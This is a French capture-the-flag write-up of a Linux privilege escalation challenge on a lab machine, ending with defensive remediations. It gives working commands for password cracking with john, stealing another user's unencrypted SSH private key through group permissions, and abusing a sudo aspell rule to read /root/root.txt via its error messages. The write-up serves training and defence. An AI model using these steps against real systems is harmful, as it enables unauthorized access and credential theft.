# Yer a Wizard #2

- **Catégorie :** privilege escalation
- **Difficulté :** easy (1000 pts)
- **Cible :** `10.10.0.8` (hogwarts)
- **Objectif :** récupérer le `root.txt`
- **Pré-requis :** accès shell en tant que `hagrid` (cf. Yer a Wizard #1)
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Shell "hagrid" (obtenu au challenge #1)
  └─> riddle.txt (mode ----------, mais on en est propriétaire → chmod +r)
        └─> ligne hex-ASCII  →  mot de passe de dumbledore : ByMerlinBeard!
              └─> su dumbledore  (membre du groupe headmaster)
                    └─> groupe headmaster peut lire /home/harry/.ssh
                          └─> clé privée id_ed25519 (non chiffrée)  →  ssh harry
                                └─> sudoers : harry NOPASSWD /usr/bin/aspell (GTFOBins)
                                      └─> aspell (root) lit /root/root.txt via un abus de --conf
                                            └─> hex → base64 → base32  →  root.txt  🏁
```

---

## Techniques utilisées

- Énumération locale (droits de fichiers, `sudo -l`, groupes, SUID)
- Contournement de permissions par la propriété du fichier (`chmod` par le owner)
- Décodage / stégano (hex-ASCII, cracking de hash SHA-512 mot-à-mot)
- Pivot latéral via appartenance de groupe (lecture d'une clé SSH privée)
- Authentification SSH par clé privée
- Abus de binaire sudo (GTFOBins - `aspell`) : lecture de fichier root
- Fuite d'information via message d'erreur (arbitrary file read par `--conf`)
- Décodage multi-couches (hex → base64 → base32)

## Outils utilisés

`chmod`, `xxd`, `john`, `su`, `ssh`, `sudo`, `aspell`, `base64`, `base32`, `find`, `getent`

---

## 1. Reconnaissance locale (compte hagrid)

Depuis le shell `hagrid`, énumération des utilisateurs et des vecteurs d'escalade classiques :

```bash
cat /etc/passwd | grep bash
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

```
hagrid:x:1000:1000::/home/hagrid:/bin/bash
harry:x:1001:1001::/home/harry:/bin/bash
dumbledore:x:1002:1002::/home/dumbledore:/bin/bash
# sudo -l : hagrid may not run sudo
# SUID : liste standard (mount, su, sudo, passwd, exim4...) -> rien d'exploitable directement
```

**Analyse :** trois comptes réels (`hagrid`, `harry`, `dumbledore`). Pas de sudo pour hagrid, pas de SUID custom. L'escalade passera par des **pivots latéraux** entre ces comptes. Dans le home de hagrid, un fichier attire l'œil : `riddle.txt`, en permissions `----------` (aucun droit).

---

## 2. riddle.txt - un fichier « illisible » qu'on possède

```bash
ls -l ~/riddle.txt
# -r-------- ... hagrid hagrid riddle.txt   (aucun droit de lecture affiché)
```

**Technique clé :** le fichier appartient à `hagrid`. Sous Linux, **le propriétaire d'un fichier peut toujours modifier ses permissions**, indépendamment des bits actuels. On se redonne donc le droit de lecture :

```bash
chmod u+r ~/riddle.txt
cat ~/riddle.txt
```

Le fichier contient un message de Dumbledore, une **ligne encodée en hexadécimal**, et une série de **hashes SHA-512** :

```
Professor dumbledore gave me this riddle... "take a crack at it, would you?"
<~13 lignes de SHA-512 (128 hex chars)>
496e20666163742c2074686973207761732073696d706c652c2074...  <- pas un hash
```

---

## 3. Décodage du riddle - mot de passe de dumbledore

### 3.1 La ligne hex-ASCII (le raccourci)

Parmi les lignes, une seule n'est **pas** un hash : toutes ses paires d'octets tombent dans la plage ASCII imprimable (`0x20`–`0x7e`). C'est de l'**hexadécimal → texte** :

```bash
echo "496e20666163742c20746869732077617320..." | xxd -r -p
```

```
In fact, this was simple, truly, the password is ByMerlinBeard!
```

**Identifiants obtenus :** `dumbledore : ByMerlinBeard!`

### 3.2 Les hashes SHA-512 (la voie longue / indice)

Le *« take a crack at it »* est littéral : chaque ligne de 128 hex est le **SHA-512 d'un mot** (preuve : `1f40fc92...` = `SHA512("a")`). Cracké avec john + rockyou :

```bash
john --format=raw-sha512 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show --format=raw-sha512 hashes.txt
```

Les mots recollés forment un **indice** (fausse piste vers le brute-force) :

> *"Look harder into this fine list, and maybe you will find a fine password."*

> Leçon : cet indice pousse vers un brute-force par wordlist - c'était un **leurre**. Le vrai chemin (clé SSH via groupe) n'a rien à voir. En CTF, un indice n'est pas toujours *le* chemin.

---

## 4. Pivot vers dumbledore - appartenance au groupe headmaster

```bash
su dumbledore      # ByMerlinBeard!
id
```

```
uid=1002(dumbledore) gid=1002(dumbledore) groups=1002(dumbledore),1003(headmaster)
```

**Analyse :** `dumbledore` est membre du groupe **`headmaster`**. C'est l'élément pivot : tout fichier lisible par ce groupe devient accessible.

```bash
getent group headmaster      # headmaster:x:1003:dumbledore
find / -group headmaster 2>/dev/null
```

```
/home/hagrid/.ssh
/home/dumbledore/.ssh
/home/harry/.ssh        <- accessible via le groupe headmaster !
```

`sudo -l` sur dumbledore = rien. Mais le `.ssh` de **harry** est en groupe `headmaster`.

---

## 5. Vol de la clé SSH de harry

```bash
ls -la /home/harry/.ssh
```

```
drwxr-x--- 1 harry headmaster ... .
-rw-r--r-- 1 harry headmaster ... authorized_keys
-rw-r--r-- 1 harry headmaster ... id_ed25519       <- clé PRIVÉE, lisible !
-rw-r--r-- 1 harry headmaster ... id_ed25519.pub
```

Le répertoire (`drwxr-x---`, groupe `headmaster`) est traversable par dumbledore, et la **clé privée `id_ed25519`** est lisible. Elle est **non chiffrée** (cipher `none`, pas de passphrase) → utilisable directement.

```bash
cat /home/harry/.ssh/id_ed25519       # -> copié sur la machine d'attaque
```

**Note :** un brute-force SSH de harry aurait échoué de toute façon - la box tourne **OpenSSH 10.0p2** avec `PerSourcePenalties` (bannissement d'IP après quelques échecs). D'où l'intérêt de la clé.

---

## 6. Connexion SSH en harry

```bash
# sur la machine d'attaque
chmod 600 harry_key
ssh -i harry_key harry@10.10.0.8
```

```
harry@hogwarts:~$
```

**Accès obtenu.** Énumération sudo :

```bash
harry@hogwarts:~$ sudo -l
```
(la règle est dans `/etc/sudoers.d/harry`, découverte en tant que dumbledore)

```
harry ALL=(root) NOPASSWD: /usr/bin/aspell
```

**Analyse :** harry peut lancer `/usr/bin/aspell` **en root, sans mot de passe, avec n'importe quels arguments**. `aspell` est un binaire **GTFOBins** → lecture de fichier arbitraire en root.

---

## 7. Lecture de root.txt via aspell (GTFOBins + abus de --conf)

### 7.1 La méthode GTFOBins standard échoue

```bash
sudo /usr/bin/aspell -c /root/root.txt      # -> n'affiche rien
```

`aspell -c` n'affiche que les lignes contenant un **mot mal orthographié**. Or `root.txt` ne contient qu'un blob encodé (chiffres/symboles) → **aucun mot flaggable** → écran vide. (À l'inverse, `sudo aspell -c /etc/shadow` s'ouvre car il regorge de « fautes ».)

### 7.2 Fuite du contenu via un message d'erreur

On force aspell à lire `root.txt` comme **fichier de configuration** : il tente de parser chaque ligne comme une option, échoue, et **réaffiche le contenu dans l'erreur** :

```bash
sudo /usr/bin/aspell --conf-dir=/root --conf=root.txt
```

```
Error: /root/root.txt:1: The key "53565a4a52564d324d315648546b56474e6a5644...50513d3d" is unknown.
```

**Explication :** aspell tourne en root → il ouvre `/root/root.txt` (inaccessible à harry directement), et le contenu fuite dans le message `The key "..." is unknown`. C'est un **arbitrary file read** propre.

---

## 8. Décodage multi-couches du flag

Le contenu fuité est de l'**hexadécimal**, qui donne du **base64**, qui donne du **base32** :

```bash
echo "53565a4a...50513d3d" | xxd -r -p | base64 -d | base32 -d
```

```
EPI{********}
```

- `xxd -r -p` : hex → texte (couche 1 = base64)
- `base64 -d` : → une chaîne base32 (`A-Z` + `2-7`)
- `base32 -d` : → **le flag**

🏁 **Challenge validé.** Root obtenu.

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais laisser une clé SSH privée lisible par un groupe** : `/home/harry/.ssh/id_ed25519` accessible au groupe `headmaster` casse toute l'isolation des comptes. Une clé privée doit être `600` et strictement personnelle.
- **Chiffrer les clés SSH avec une passphrase** : une clé privée non chiffrée volée = accès immédiat.
- **Ne pas donner un binaire puissant via sudo** : `aspell` (comme `vi`, `less`, `awk`…) permet la lecture/exécution arbitraire (GTFOBins). Restreindre au strict nécessaire, ou utiliser des wrappers sûrs.
- **La propriété d'un fichier prime sur ses permissions** : mettre un fichier en `----------` ne le protège pas de son propriétaire (`chmod`). Pour restreindre l'accès, il faut changer le **propriétaire**, pas seulement les bits.
- **L'encodage n'est pas du chiffrement** : hex/base64/base32, même empilés, sont triviaux à inverser. Ne jamais s'en servir pour « protéger » un secret.
- **Ne pas fuiter d'infos dans les messages d'erreur** : un parseur qui réaffiche le contenu qu'il n'a pas su lire ouvre un vecteur de lecture arbitraire.
